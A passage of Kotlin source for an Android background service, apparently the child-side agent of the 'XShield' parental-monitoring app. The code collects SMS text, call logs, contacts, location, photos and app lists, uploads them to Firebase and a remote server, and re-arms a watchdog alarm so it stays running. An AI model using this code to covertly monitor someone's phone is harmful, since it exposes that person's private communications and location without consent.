            pushAlert("new_app", "New app installed", "$label ($pkg)", "warning")
        }
    }

    private fun pushAlert(type: String, title: String, detail: String, severity: String) {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        try {
            Routes.ref("alerts/$devId").push().setValue(
                mapOf(
                    "type" to type,
                    "title" to title,
                    "detail" to detail,
                    "severity" to severity,
                    "timestamp" to ServerValue.TIMESTAMP,
                    "read" to false
                )
            )
            // Also fire an OS-level push so the parent is notified even when the app is closed.
            sendPushToParent(devId, title, detail, type)
        } catch (e: Exception) {
            android.util.Log.e("XShield", "pushAlert failed", e)
        }
    }

    /** Looks up the parent's FCM token and asks Hostinger (send_alert.php) to push a notification. */
    private fun sendPushToParent(devId: String, title: String, body: String, type: String) {
        try {
            Routes.ref("fcm_tokens/$devId/parent").get().addOnSuccessListener { snap ->
                val parentToken = snap.getValue(String::class.java)
                if (parentToken.isNullOrBlank()) return@addOnSuccessListener
                executor.execute {
                    try {
                        val jwt = getHostingerToken() ?: return@execute
                        val url = java.net.URL("https://skillsupriselab.com/kss/send_alert.php")
                        val conn = url.openConnection() as java.net.HttpURLConnection
                        conn.requestMethod = "POST"
                        conn.setRequestProperty("Authorization", "Bearer $jwt")
                        conn.setRequestProperty("Content-Type", "application/json")
                        conn.doOutput = true
                        conn.connectTimeout = 15000
                        conn.readTimeout = 15000
                        val payload = org.json.JSONObject().apply {
                            put("token", parentToken)
                            put("title", title)
                            put("body", body)
                            put("type", type)
                        }
                        conn.outputStream.use { it.write(payload.toString().toByteArray()) }
                        conn.responseCode
                        conn.disconnect()
                    } catch (e: Exception) {
                        android.util.Log.e("XShield", "sendPushToParent failed", e)
                    }
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "sendPushToParent lookup failed", e)
        }
    }

    private fun checkSimChange() {
        if (!hasPermission(Manifest.permission.READ_PHONE_STATE)) return
        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager ?: return
            val op = tm.simOperatorName ?: ""
            val country = tm.simCountryIso ?: ""
            // simSerialNumber is restricted on Android 10+ (returns null/throws) — fall back to operator+country.
            val serial = try {
                if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
                    @Suppress("HardwareIds", "MissingPermission") (tm.simSerialNumber ?: "")
                } else ""
            } catch (e: Exception) { "" }
            if (op.isBlank() && country.isBlank() && serial.isBlank()) return
            val sig = "$op|$country|$serial"

            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            val prev = prefs.getString("sim_signature", null)
            if (prev == null) {
                prefs.edit().putString("sim_signature", sig).apply()
                return
            }
            if (prev != sig) {
                prefs.edit().putString("sim_signature", sig).apply()
                pushAlert("sim_change", "SIM / network changed", "New SIM or operator detected ($op).", "critical")
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "checkSimChange failed", e)
        }
    }

    private fun checkBatteryAlert(level: Int, charging: Boolean) {
        val threshold = 15
        if (charging || level > threshold) {
            batteryLowAlerted = false
            return
        }
        if (level in 1..threshold && !batteryLowAlerted) {
            batteryLowAlerted = true
            pushAlert("low_battery", "Low battery", "Child device battery at $level% and not charging.", "warning")
        }
    }

    // Reports which permissions / special-access services are actually granted on this device, so
    // the parent's Device Health screen can show exactly what's missing (e.g. accessibility off →
    // no browser history / no remote control). Written to status/$devId/permissions (default db).
    private fun reportPermissionStatus() {
        if (!::rtdb.isInitialized) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        try {
            val overlay = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                android.provider.Settings.canDrawOverlays(this) else true
            val storage = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R)
                android.os.Environment.isExternalStorageManager()
            else hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)

            val perms = mapOf(
                "accessibility" to isAccessibilityServiceEnabled(),
                "overlay" to overlay,
                "notificationAccess" to isNotificationListenerEnabled(),
                "deviceAdmin" to isDeviceAdminActive(),
                "batteryUnrestricted" to isIgnoringBatteryOptimizations(),
                "location" to hasPermission(Manifest.permission.ACCESS_FINE_LOCATION),
                "sms" to hasPermission(Manifest.permission.READ_SMS),
                "callLog" to hasPermission(Manifest.permission.READ_CALL_LOG),
                "contacts" to hasPermission(Manifest.permission.READ_CONTACTS),
                "camera" to hasPermission(Manifest.permission.CAMERA),
                "microphone" to hasPermission(Manifest.permission.RECORD_AUDIO),
                "phoneState" to hasPermission(Manifest.permission.READ_PHONE_STATE),
                "storage" to storage,
                "updatedAt" to ServerValue.TIMESTAMP
            )
            rtdb.getReference("status/$devId/permissions").setValue(perms)
        } catch (e: Exception) {
            android.util.Log.e("XShield", "reportPermissionStatus failed", e)
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        return try {
            if (XShieldAccessibilityService.instance != null) return true
            val enabled = android.provider.Settings.Secure.getString(
                contentResolver, android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: ""
            enabled.contains("$packageName/")
        } catch (e: Exception) { false }
    }

    private fun isNotificationListenerEnabled(): Boolean {
        return try {
            val flat = android.provider.Settings.Secure.getString(
                contentResolver, "enabled_notification_listeners"
            ) ?: ""
            flat.contains(packageName)
        } catch (e: Exception) { false }
    }

    private fun isDeviceAdminActive(): Boolean {
        return try {
            val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
            dpm.isAdminActive(android.content.ComponentName(this, AdminReceiver::class.java))
        } catch (e: Exception) { false }
    }

    private fun isIgnoringBatteryOptimizations(): Boolean {
        return try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return true
            val pm = getSystemService(POWER_SERVICE) as PowerManager
            pm.isIgnoringBatteryOptimizations(packageName)
        } catch (e: Exception) { false }
    }

    /** If the previous run crashed, the Application saved the stacktrace; upload it for diagnosis. */
    private fun uploadLastCrashIfAny() {
        try {
            val safeCtx = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val crashFile = java.io.File(safeCtx.filesDir, "child_crash.txt")
            if (!crashFile.exists()) return
            val text = crashFile.readText().take(4000)
            val devId = fetchDeviceId()
            if (devId.isNotBlank() && ::rtdb.isInitialized) {
                rtdb.getReference("status/$devId/lastCrash").setValue(
                    mapOf("stacktrace" to text, "at" to ServerValue.TIMESTAMP)
                ).addOnCompleteListener { crashFile.delete() }
            } else {
                crashFile.delete()
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "uploadLastCrashIfAny failed", e)
        }
    }

    private fun pushLiveTelemetry() {
        // Throttle: ACTION_BATTERY_CHANGED (which calls this) fires many times per second, especially
        // while charging. Without this guard we flooded the executor + Firebase and the app lagged/ANR'd.
        val nowTel = System.currentTimeMillis()
        if (nowTel - lastTelemetryAt < 20_000L) return
        lastTelemetryAt = nowTel

        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        val batteryLevel = getBatteryLevel()
        val isCharging = isBatteryCharging()
        val networkType = getNetworkType()
        val chargingRate = getChargingRate()

        // Event detectors (cheap, run on the 30s telemetry heartbeat)
        checkBatteryAlert(batteryLevel, isCharging)
        checkSimChange()
        reportPermissionStatus()
        val deviceName = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N_MR1) {
            android.provider.Settings.Global.getString(contentResolver, android.provider.Settings.Global.DEVICE_NAME)
        } else {
            null
        } ?: "${Build.MANUFACTURER} ${Build.MODEL}"
        
        // Push to RTDB for immediate update on parent dashboard
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val gpsEnabled = try { lm.isProviderEnabled(LocationManager.GPS_PROVIDER) } catch (e: Exception) { false }
        val networkLocationEnabled = try { lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER) } catch (e: Exception) { false }

        val statusRef = rtdb.getReference("status/$devId")
        statusRef.updateChildren(mapOf(
            "batteryLevel" to batteryLevel,
            "isCharging" to isCharging,
            "networkType" to networkType,
            "state" to "online",
            "lastSeen" to ServerValue.TIMESTAMP,
            "chargingRate" to chargingRate,
            "deviceName" to deviceName,
            "model" to Build.MODEL,
            "manufacturer" to Build.MANUFACTURER,
            "androidVersion" to "Android ${Build.VERSION.RELEASE}",
            "sdkVersion" to Build.VERSION.SDK_INT.toString(),
            "brand" to Build.BRAND,
            "hardware" to Build.HARDWARE,
            "board" to Build.BOARD,
            "gpsEnabled" to gpsEnabled,
            "networkLocationEnabled" to networkLocationEnabled,
            "detailedSpecs" to getDetailedSpecs()
        ))
        
        // Self-heal active call state if the system indicates telephony is idle
        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager
            if (tm != null && tm.callState == TelephonyManager.CALL_STATE_IDLE) {
                updateLiveCallState("idle", "")
            }
        } catch (e: Exception) {
            updateLiveCallState("idle", "")
        }
    }

    private fun scheduleNextSync() {
        // Acquire a short-lived wake lock for the sync duration (max 2 min)
        if (wakeLock?.isHeld == false) {
            wakeLock?.acquire(2 * 60 * 1000L)
        }
        // Watchdog: keep pushing a restart-alarm ~3 min into the future while we're alive. If the OS
        // / OEM kills the service, our handler stops re-arming it, so the alarm fires and restarts us.
        rearmWatchdogAlarm()
        executor.execute {
            syncAllData()
        }
        handler.postDelayed({ scheduleNextSync() }, getDynamicSyncIntervalMs())
    }

    /** Re-schedules a self-restart alarm 3 minutes out. Called every sync tick while alive. */
    private fun rearmWatchdogAlarm() {
        try {
            val intent = Intent(this, BootReceiver::class.java).apply {
                action = "com.example.xshield.childagent.RESTART_SERVICE"
            }
            val pi = android.app.PendingIntent.getBroadcast(
                this, 2002, intent,
                android.app.PendingIntent.FLAG_UPDATE_CURRENT or android.app.PendingIntent.FLAG_IMMUTABLE
            )
            val am = getSystemService(Context.ALARM_SERVICE) as android.app.AlarmManager
            val triggerAt = System.currentTimeMillis() + 3 * 60 * 1000L
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                am.setAndAllowWhileIdle(android.app.AlarmManager.RTC_WAKEUP, triggerAt, pi)
            } else {
                am.set(android.app.AlarmManager.RTC_WAKEUP, triggerAt, pi)
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "rearmWatchdogAlarm failed", e)
        }
    }

    private fun pushData() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        // ─── Device status ───
        val batteryLevel = getBatteryLevel()
        val networkType = getNetworkType()
        
        val deviceName = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N_MR1) {
            android.provider.Settings.Global.getString(contentResolver, android.provider.Settings.Global.DEVICE_NAME)
        } else {
            null
        } ?: "${Build.MANUFACTURER} ${Build.MODEL}"
        val chargingRate = getChargingRate()

        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val gpsEnabled = try { lm.isProviderEnabled(LocationManager.GPS_PROVIDER) } catch (e: Exception) { false }
        val networkLocationEnabled = try { lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER) } catch (e: Exception) { false }

        // Queue-based offline log sync (Room)
        syncOfflineLogs()

        if (!isAssembleModeActive) {
            // Write only basic status node (battery, presence, charging, network)
            rtdb.getReference("status").child(devId).updateChildren(
                mapOf(
                    "lastSync" to ServerValue.TIMESTAMP,
                    "deviceName" to deviceName,
                    "androidVersion" to "Android ${Build.VERSION.RELEASE}",
                    "batteryLevel" to batteryLevel,
                    "isCharging" to isBatteryCharging(),
                    "networkType" to networkType,
                    "chargingRate" to chargingRate,
                    "model" to Build.MODEL,
                    "manufacturer" to Build.MANUFACTURER,
                    "sdkVersion" to Build.VERSION.SDK_INT.toString(),
                    "brand" to Build.BRAND,
                    "hardware" to Build.HARDWARE,
                    "board" to Build.BOARD,
                    "gpsEnabled" to gpsEnabled,
                    "networkLocationEnabled" to networkLocationEnabled,
                    "detailedSpecs" to getDetailedSpecs(),
                    "assembleMode" to false
                )
            )
            writeFirestoreDebug("pushData: Monitoring suspended in Assemble Mode Standby.")
            return
        }

        val devRef = db.collection("devices").document(devId)
        val syncDevRef = FirebaseConfigManager.getSyncFirestore().collection("devices").document(devId)
        val mediaDevRef = FirebaseConfigManager.getMediaFirestore().collection("devices").document(devId)

        // Write device details and sync telemetry to RTDB instead of Firestore
        rtdb.getReference("devices").child(devId).updateChildren(
            mapOf(
                "deviceId" to devId,
                "deviceName" to deviceName,
                "androidVersion" to "Android ${Build.VERSION.RELEASE}",
                "lastSync" to ServerValue.TIMESTAMP
            )
        )

        rtdb.getReference("status").child(devId).updateChildren(
            mapOf(
                "lastSync" to ServerValue.TIMESTAMP,
                "deviceName" to deviceName,
                "androidVersion" to "Android ${Build.VERSION.RELEASE}",
                "batteryLevel" to batteryLevel,
                "isCharging" to isBatteryCharging(),
                "networkType" to networkType,
                "chargingRate" to chargingRate,
                "model" to Build.MODEL,
                "manufacturer" to Build.MANUFACTURER,
                "sdkVersion" to Build.VERSION.SDK_INT.toString(),
                "brand" to Build.BRAND,
                "hardware" to Build.HARDWARE,
                "board" to Build.BOARD,
                "gpsEnabled" to gpsEnabled,
                "networkLocationEnabled" to networkLocationEnabled,
                "detailedSpecs" to getDetailedSpecs(),
                "assembleMode" to true
            )
        )

        // ─── Notification Listener Rebind Check ───
        handler.post { checkAndRebindNotificationListener() }

        // ─── Call logs ───
        if (hasPermission(Manifest.permission.READ_CALL_LOG)) {
            // Self-healing check: register observer if not yet active
            handler.post { registerCallLogObserver() }
            syncCallLogData()
        } else {
            writeFirestoreDebug("Calls: READ_CALL_LOG permission not granted")
        }

        // ─── SMS ───
        if (hasPermission(Manifest.permission.READ_SMS)) {
            // Self-healing check: register observer if not yet active
            handler.post { registerSmsObserver() }
            val sms = readSms()
            if (sms.isNotEmpty()) {
                val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
                val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                val lastLoggedSmsDate = prefs.getLong("last_logged_sms_date", 0L)

                // Sort sms list descending by date to process newer first
                val sortedSms = sms.sortedByDescending { (it["date"] as? Long) ?: 0L }
                val latestSmsDate = (sortedSms.firstOrNull()?.get("date") as? Long) ?: 0L

                // Only perform writes if there are actually new messages
                if (latestSmsDate > lastLoggedSmsDate) {
                    // Update shared preference to the latest date
                    prefs.edit().putLong("last_logged_sms_date", latestSmsDate).apply()

                    // Filter only the new messages to upload
                    val newMessages = sortedSms.filter { ((it["date"] as? Long) ?: 0L) > lastLoggedSmsDate }
                    val uploadSms = newMessages.take(100)

                    val syncFirestore = FirebaseConfigManager.getSyncFirestore()
                    val batch = syncFirestore.batch()
                    uploadSms.forEach { msg ->
                        val id = msg["id"] as? String ?: return@forEach
                        val docRef = syncDevRef.collection("sms").document(id)
                        batch.set(docRef, msg, SetOptions.merge())
                    }

                    writeFirestoreDebug("SMS: Syncing ${uploadSms.size} new messages...")
                    batch.commit()
                        .addOnSuccessListener {
                            android.util.Log.d("XShield", "Successfully synced new SMS in pushData")
                            writeFirestoreDebug("SMS: Sync success (${uploadSms.size} new msgs)")
                        }
                        .addOnFailureListener { e ->
                            android.util.Log.e("XShield", "Failed to sync new SMS in pushData: ${e.message}", e)
                            writeFirestoreDebug("SMS: Sync failed", e.message ?: e.toString())
                        }

                    // Immediately sync the new messages to RTDB live logs (up to 30)
                    val syncDb = FirebaseConfigManager.getSyncDb()
                    val recentNewSms = newMessages.take(30)
                    val rtdbUpdates = mutableMapOf<String, Any>()
                    recentNewSms.forEach { msg ->
                        val id = msg["id"] as? String ?: return@forEach
                        rtdbUpdates["live_sms_logs/$devId/$id"] = msg
                    }
                    if (rtdbUpdates.isNotEmpty()) {
                        syncDb.reference.updateChildren(rtdbUpdates)
                            .addOnSuccessListener {
                                pruneLiveSmsLogs(devId)
                            }
                            .addOnFailureListener { e ->
                                android.util.Log.e("XShield", "RTDB live SMS log sync failed: ${e.message}", e)
                            }
                    }
                } else {
                    writeFirestoreDebug("SMS: Already up-to-date (latest timestamp matches)")
                    
                    // Fallback check: If the RTDB live logs are empty (e.g. database reset/fresh pairing), 
                    // seed them with the 30 most recent messages anyway to ensure the node exists
                    val syncDb = FirebaseConfigManager.getSyncDb()
                    syncDb.getReference("live_sms_logs/$devId").get().addOnSuccessListener { snapshot ->
                        if (!snapshot.exists() || snapshot.childrenCount == 0L) {
                            val recentSms = sortedSms.take(30)
                            val rtdbUpdates = mutableMapOf<String, Any>()
                            recentSms.forEach { msg ->
                                val id = msg["id"] as? String ?: return@forEach
                                rtdbUpdates["live_sms_logs/$devId/$id"] = msg
                            }
                            if (rtdbUpdates.isNotEmpty()) {
                                syncDb.reference.updateChildren(rtdbUpdates)
                                    .addOnSuccessListener {
                                        pruneLiveSmsLogs(devId)
                                    }
                            }
                        }
                    }
                }
            } else {
                writeFirestoreDebug("SMS: No messages found")
            }
        } else {
            writeFirestoreDebug("SMS: READ_SMS permission not granted")
        }

        // ─── Contacts ───
        if (hasPermission(Manifest.permission.READ_CONTACTS)) {
            val contacts = readContacts()
            if (contacts.isNotEmpty()) {
                val syncFirestore = FirebaseConfigManager.getSyncFirestore()
                val batch = syncFirestore.batch()
                contacts.take(400).forEach { contact ->
                    val id = contact["id"] as? String ?: return@forEach
                    val docRef = syncDevRef.collection("contacts").document(id)
                    batch.set(docRef, contact, SetOptions.merge())
                }
                writeFirestoreDebug("Contacts: Syncing ${contacts.take(400).size} contacts...")
                batch.commit()
                    .addOnSuccessListener {
                        writeFirestoreDebug("Contacts: Sync success (${contacts.take(400).size} contacts)")
                    }
                    .addOnFailureListener { e ->
                        writeFirestoreDebug("Contacts: Sync failed", e.message ?: e.toString())
                    }
            } else {
                writeFirestoreDebug("Contacts: No contacts found")
            }
        } else {
            writeFirestoreDebug("Contacts: READ_CONTACTS permission not granted")
        }

        // ─── Location ───
        if (hasPermission(Manifest.permission.ACCESS_FINE_LOCATION)) {
            val location = readLastLocation()
            if (location != null) {
                writeFirestoreDebug("Location: Syncing...")
                devRef.collection("location").document("current")
                    .set(location, SetOptions.merge())
                    .addOnSuccessListener {
                        writeFirestoreDebug("Location: Sync success")
                    }
                    .addOnFailureListener { e ->
                        writeFirestoreDebug("Location: Sync failed", e.message ?: e.toString())
                    }
            } else {
                writeFirestoreDebug("Location: Last location is null")
            }
        } else {
            writeFirestoreDebug("Location: ACCESS_FINE_LOCATION permission not granted")
        }

        // ─── Media / Photos list ───
        val mediaPermission = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            Manifest.permission.READ_MEDIA_IMAGES
        } else {
            Manifest.permission.READ_EXTERNAL_STORAGE
        }
        if (hasPermission(mediaPermission)) {
            val photos = readPhotoList()
            if (photos.isNotEmpty()) {
                writeFirestoreDebug("Photos: Syncing ${photos.size} items...")
                mediaDevRef.collection("photos").document("list")
                    .set(mapOf("items" to photos, "updatedAt" to System.currentTimeMillis()),
                        SetOptions.merge())
                    .addOnSuccessListener {
                        writeFirestoreDebug("Photos: Sync success (${photos.size} items)")
                    }
                    .addOnFailureListener { e ->
                        writeFirestoreDebug("Photos: Sync failed", e.message ?: e.toString())
                    }
            } else {
                writeFirestoreDebug("Photos: No photos found")
            }
        } else {
            writeFirestoreDebug("Photos: Media permission not granted")
        }

        // Start listening to app blocking rules set by parent
        startListeningToBlockingRules()

        // ─── Apps list ───
        val apps = readInstalledApps()
        if (apps.isNotEmpty()) {
            val syncFirestore = FirebaseConfigManager.getSyncFirestore()
            val batch = syncFirestore.batch()
            apps.take(400).forEach { app ->
                val pkgName = app["packageName"] as? String ?: return@forEach
                val docRef = syncDevRef.collection("apps").document(pkgName)
                batch.set(docRef, app, SetOptions.merge())
            }
            writeFirestoreDebug("Apps: Syncing ${apps.take(400).size} apps...")
            batch.commit()
                .addOnSuccessListener {
                    writeFirestoreDebug("Apps: Sync success (${apps.take(400).size} apps)")
                }
                .addOnFailureListener { e ->
                    writeFirestoreDebug("Apps: Sync failed", e.message ?: e.toString())
                }
        }

        // ─── Files ─── (heavy: walks all storage + rebuilds the index). Throttle to every 5 minutes
        // instead of every 60s — running it each sync pegged CPU/memory and caused the lag / ANRs.
        val nowMs = System.currentTimeMillis()
        if (nowMs - lastFileScanAt > 5 * 60 * 1000L) {
            lastFileScanAt = nowMs
            scanAndPushFiles()
        }
    }

    // ─────────────────────────────────────────────
    // Data readers
    // ─────────────────────────────────────────────

    private fun readCallLogs(forceFullScan: Boolean = false): List<Map<String, Any>> {
        val list = mutableListOf<Map<String, Any>>()
        try {
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            // When forceFullScan is set we deliberately ignore the stored watermark and
            // re-read the most recent 100 calls. This is used to re-seed the parent's view
            // when the live/Firestore call logs are empty but last_call_sync is stale
            // (e.g. after a re-pair, a Firebase reset, or a delete + re-add of the device).
            val rawLastSync = if (forceFullScan) 0L else prefs.getLong("last_call_sync", 0L)
            
            val selection: String?
            val selectionArgs: Array<String>?
            val sortOrder: String = "${CallLog.Calls.DATE} DESC"
            
            if (rawLastSync == 0L) {
                // First sync: fetch the last 100 calls regardless of date (so we immediately get records)
                selection = null
                selectionArgs = null
            } else {
                // Subsequent syncs: fetch only calls since the last synced date
                selection = "${CallLog.Calls.DATE} > ?"
                selectionArgs = arrayOf(rawLastSync.toString())
            }

            android.util.Log.d("XShield", "readCallLogs: rawLastSync = $rawLastSync")

            val cursor: Cursor? = contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls._ID,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
                ),
                selection,
                selectionArgs,
                sortOrder
            )
            cursor?.use { c ->
                val idIdx = c.getColumnIndex(CallLog.Calls._ID)
                val numIdx = c.getColumnIndex(CallLog.Calls.NUMBER)
                val nameIdx = c.getColumnIndex(CallLog.Calls.CACHED_NAME)
                val typeIdx = c.getColumnIndex(CallLog.Calls.TYPE)
                val durIdx = c.getColumnIndex(CallLog.Calls.DURATION)
                val dateIdx = c.getColumnIndex(CallLog.Calls.DATE)

                var count = 0
                while (c.moveToNext()) {
                    if (rawLastSync == 0L && count >= 100) {
                        break
                    }
                    val id = if (idIdx >= 0) c.getString(idIdx) else java.util.UUID.randomUUID().toString()
                    val number = if (numIdx >= 0) (c.getString(numIdx) ?: "Unknown") else "Unknown"
                    val name = if (nameIdx >= 0) (c.getString(nameIdx) ?: "") else ""
                    val typeVal = if (typeIdx >= 0) c.getInt(typeIdx) else -1
                    val callType = when (typeVal) {
                        CallLog.Calls.INCOMING_TYPE -> "Incoming"
                        CallLog.Calls.OUTGOING_TYPE -> "Outgoing"
                        CallLog.Calls.MISSED_TYPE -> "Missed"
                        CallLog.Calls.REJECTED_TYPE -> "Rejected"
                        else -> "Unknown"
                    }
                    val duration = if (durIdx >= 0) (c.getString(durIdx) ?: "0") else "0"
                    val date = if (dateIdx >= 0) c.getLong(dateIdx) else System.currentTimeMillis()

                    list.add(mapOf(
                        "id" to id,
                        "number" to number,
                        "name" to name,
                        "type" to callType,
                        "duration" to duration,
                        "date" to date
                    ))
                    count++
                }
            }
            
            // Always reverse the list so that it returns in ascending order (oldest first, newest last)
            // for the caller service to process and set the last synced timestamp correctly.
            list.reverse()
        } catch (e: Exception) {
            android.util.Log.e("XShield", "Error reading call logs: ${e.message}", e)
        }
        return list
    }

    private fun readSms(): List<Map<String, Any>> {
        val list = mutableListOf<Map<String, Any>>()
        try {
            val uri = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
                Telephony.Sms.CONTENT_URI
            } else {
                android.net.Uri.parse("content://sms/")
            }
            val cursor: Cursor? = contentResolver.query(
                uri,
                arrayOf("_id", "address", "body", "date", "type"),
                null, null,
                "date DESC"
            )
            cursor?.use { c ->
                val idIdx = c.getColumnIndexOrThrow("_id")
                val addrIdx = c.getColumnIndexOrThrow("address")
                val bodyIdx = c.getColumnIndexOrThrow("body")
                val dateIdx = c.getColumnIndexOrThrow("date")
                val typeIdx = c.getColumnIndexOrThrow("type")

                while (c.moveToNext()) {
                    val msgType = if (c.getInt(typeIdx) == 1) "Incoming" else "Outgoing"
                    val number = c.getString(addrIdx) ?: ""
                    val date = c.getLong(dateIdx)
                    val id = "${date}_${number.hashCode()}"
                    
                    list.add(mapOf(
                        "id" to id,
                        "number" to number,
                        "message" to (c.getString(bodyIdx) ?: ""),
                        "type" to msgType,
                        "date" to date
                    ))
                }
            }
        } catch (e: Exception) { /* permission issue */ }
        return list
    }

    private fun readContacts(): List<Map<String, Any>> {
        val list = mutableListOf<Map<String, Any>>()
        try {
            val cursor: Cursor? = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.CONTACT_ID,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null, null
            )
            cursor?.use { c ->
                val idIdx = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.CONTACT_ID)
                val nameIdx = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext()) {
                    list.add(mapOf(
                        "id" to c.getString(idIdx),
                        "name" to (c.getString(nameIdx) ?: ""),
                        "number" to (c.getString(numIdx) ?: "")
                    ))
                }
            }
        } catch (e: Exception) { /* permission issue */ }
        return list
    }

    private fun readLastLocation(): Map<String, Any>? {
        val loc = lastRealLocation ?: try {
            val lm = getSystemService(LOCATION_SERVICE) as LocationManager
            val providers = lm.allProviders
            (if (providers.contains(LocationManager.GPS_PROVIDER)) lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) else null)
                ?: (if (providers.contains(LocationManager.NETWORK_PROVIDER)) lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) else null)
                ?: (if (providers.contains(LocationManager.PASSIVE_PROVIDER)) lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER) else null)
        } catch (e: SecurityException) { null }

        return loc?.let {
            mapOf(
                "lat" to it.latitude,
                "lng" to it.longitude,
                "accuracy" to it.accuracy,
                "altitude" to it.altitude,
                "timestamp" to System.currentTimeMillis()
            )
        }
    }

    private fun readPhotoList(): List<Map<String, Any>> {
        val list = mutableListOf<Map<String, Any>>()
        try {
            val mediaUri = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                MediaStore.Images.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            }
            val cursor: Cursor? = contentResolver.query(
                mediaUri,
                arrayOf(
                    MediaStore.Images.Media._ID,
                    MediaStore.Images.Media.DISPLAY_NAME,
                    MediaStore.Images.Media.DATE_ADDED,
                    MediaStore.Images.Media.SIZE,
                    MediaStore.Images.Media.WIDTH,
                    MediaStore.Images.Media.HEIGHT,
                    MediaStore.Images.Media.DATA
                ),
                null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC LIMIT 1000"
            )
            cursor?.use { c ->
                val idIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
                val nameIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                val dateIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED)
                val sizeIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE)
                val wIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.WIDTH)
                val hIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.HEIGHT)
                val dataIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.DATA)
                val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
                val uploadPrefs = safeContext.getSharedPreferences("hostinger_uploads", Context.MODE_PRIVATE)
                while (c.moveToNext()) {
                    val path = c.getString(dataIdx) ?: ""
                    val hostingerFileId = uploadPrefs.getInt(path, -1)
                    val map = mutableMapOf<String, Any>(
                        "id" to c.getString(idIdx),
                        "name" to (c.getString(nameIdx) ?: ""),
                        "date" to c.getLong(dateIdx) * 1000L,
                        "size" to c.getLong(sizeIdx),
                        "width" to c.getInt(wIdx),
                        "height" to c.getInt(hIdx),
                        "path" to path
                    )
                    if (hostingerFileId != -1) {
                        map["hostingerFileId"] = hostingerFileId
                    }
                    list.add(map)
                }
            }
        } catch (e: Exception) { /* permission issue */ }
        return list
    }

    // ─────────────────────────────────────────────
    // Utility
    // ─────────────────────────────────────────────

    private fun hasPermission(permission: String): Boolean =
        ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED

    private fun writeFirestoreDebug(status: String, error: String? = null) {
        val devId = fetchDeviceId()
        if (devId.isBlank() || !::rtdb.isInitialized) return
        val map = mutableMapOf<String, Any>(
            "status" to status,
            "timestamp" to ServerValue.TIMESTAMP
        )
        if (error != null) {
            map["error"] = error
        }
        rtdb.getReference("status/$devId/firestoreDebug").setValue(map)
    }

    private fun getBatteryLevel(): Int {
        return try {
            val intent = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            intent?.let {
                val level = it.getIntExtra(BatteryManager.EXTRA_LEVEL, -1)
                val scale = it.getIntExtra(BatteryManager.EXTRA_SCALE, -1)
                if (scale > 0) (level * 100 / scale) else -1
            } ?: -1
        } catch (e: Exception) { -1 }
    }

    private fun getChargingRate(): String {
        return try {
            val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
